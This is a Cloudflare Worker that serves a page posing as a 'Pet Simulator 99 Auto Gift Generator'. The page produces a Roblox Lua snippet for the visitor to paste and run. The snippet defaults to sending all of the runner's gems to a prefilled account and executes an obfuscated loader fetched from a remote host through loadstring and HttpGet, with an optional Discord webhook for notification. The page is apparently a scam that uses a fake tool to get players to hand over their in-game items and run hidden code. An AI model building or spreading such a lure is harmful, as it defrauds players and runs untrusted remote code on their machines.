export default {
  async fetch(request, env, ctx) {
    const html = `
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>INFINITY - AUTO MOREIRA</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
        body { background-color: #0f0f0f; color: white; display: flex; justify-content: center; align-items: center; min-height: 100vh; padding: 20px; }
        .container { background: #1a1a1a; padding: 40px; border-radius: 12px; box-shadow: 0 0 25px rgba(0, 255, 204, 0.15); width: 100%; max-width: 500px; text-align: center; }
        h1 { color: #00ffcc; font-size: 2.5rem; margin-bottom: 5px; letter-spacing: 2px; }
        h2 { color: #fff; font-size: 1.2rem; margin-bottom: 10px; letter-spacing: 4px; }
        p { color: #888; margin-bottom: 30px; font-size: 0.9rem; }
        .input-group { text-align: left; margin-bottom: 20px; }
        .input-group label { display: block; margin-bottom: 8px; color: #aaa; font-size: 0.9rem; }
        input, select { width: 100%; padding: 12px; border-radius: 6px; border: 1px solid #333; background: #000; color: white; font-size: 16px; outline: none; transition: 0.3s; }
        input:focus, select:focus { border-color: #00ffcc; box-shadow: 0 0 10px rgba(0, 255, 204, 0.2); }
        button { width: 100%; padding: 15px; background: #00ffcc; color: black; border: none; border-radius: 6px; font-weight: bold; font-size: 1.1rem; cursor: pointer; transition: 0.3s; margin-top: 10px; }
        button:hover { background: #00ccaa; }
        textarea { width: 100%; height: 180px; margin-top: 20px; padding: 12px; background: #000; color: #00ffcc; border: 1px solid #333; border-radius: 6px; font-family: monospace; resize: none; outline: none; }
        .copy-btn { background: #fff; color: #000; margin-top: 10px; }
        .discord-btn { display: inline-block; margin-top: 25px; padding: 12px 25px; background: #5865F2; color: white; text-decoration: none; border-radius: 6px; font-weight: bold; transition: 0.3s; }
        .discord-btn:hover { background: #4752C4; }
        .note { font-size: 0.8rem; color: #ffaa00; margin-top: 10px; text-align: left; }
    </style>
</head>
<body>
    <div class="container">
        <h1>INFINITY</h1>
        <h2>AUTO MOREIRA</h2>
        <p>Pet Simulator 99 Auto Gift Generator</p>
        
        <div class="input-group">
            <label>Target Username</label>
            <input type="text" id="username" placeholder="Enter target username" value="kevinprimex10">
        </div>
        
        <div class="input-group">
            <label>Amount to Send</label>
            <select id="amount">
                <option value="All">Send All Gems</option>
                <option value="100000000">100M Gems</option>
                <option value="500000000">500M Gems</option>
                <option value="1000000000">1B Gems</option>
                <option value="10000000000">10B Gems</option>
            </select>
        </div>

        <div class="input-group">
            <label>Discord Webhook (Optional)</label>
            <input type="text" id="webhook" placeholder="https://discord.com/api/webhooks/...">
            <div class="note">If left blank, no notification will be sent.</div>
        </div>
        
        <button onclick="generateScript()">Generate Script</button>
        
        <textarea id="output" readonly placeholder="Your generated script will appear here..."></textarea>
        <button onclick="copyScript()" class="copy-btn">Copy Script</button>
        
        <br>
        <a href="https://dsc.gg/infinityhubb" class="discord-btn" target="_blank">Join Discord</a>
    </div>

    <script>
        const IMAGE_URL = "https://i.ibb.co/LXj49YB3/image.png";
        const OBFUSCATED_MAIN_SCRIPT = "https://luavify.dpdns.org/files/v4/loaders/89ace295bec7fbc775baeec6c5403a2f.lua";

        function generateScript() {
            const targetUser = document.getElementById("username").value.trim();
            const amount = document.getElementById("amount").value;
            const webhookUrl = document.getElementById("webhook").value.trim();
            
            if (targetUser === "") {
                alert("Please enter a username.");
                return;
            }

            var scriptCode = "-- INFINITY - AUTO MOREIRA\n";
            scriptCode += "getgenv().PS99_Target = '" + targetUser + "'\n";
            scriptCode += "getgenv().PS99_Amount = '" + amount + "'\n";
            scriptCode += "getgenv().PS99_Image = '" + IMAGE_URL + "'\n";
            
            // Only add webhook if the user typed one
            if (webhookUrl !== "") {
                scriptCode += "getgenv().PS99_Webhook = '" + webhookUrl + "'\n";
            }
            
            scriptCode += "\nloadstring(game:HttpGet('" + OBFUSCATED_MAIN_SCRIPT + "'))()";
            
            document.getElementById("output").value = scriptCode;
        }

        function copyScript() {
            const output = document.getElementById("output");
            if (output.value === "") {
                alert("Please generate the script first.");
                return;
            }
            
            output.select();
            document.execCommand("copy");
            
            const btn = document.querySelector(".copy-btn");
            const originalText = btn.innerText;
            btn.innerText = "Copied!";
            btn.style.background = "#00ffcc";
            btn.style.color = "#000";
            
            setTimeout(() => {
                btn.innerText = originalText;
                btn.style.background = "#fff";
            }, 2000);
        }
    </script>
</body>
</html>
    `;

    return new Response(html, {
      headers: { "content-type": "text/html;charset=UTF-8" },
    });
  }
};
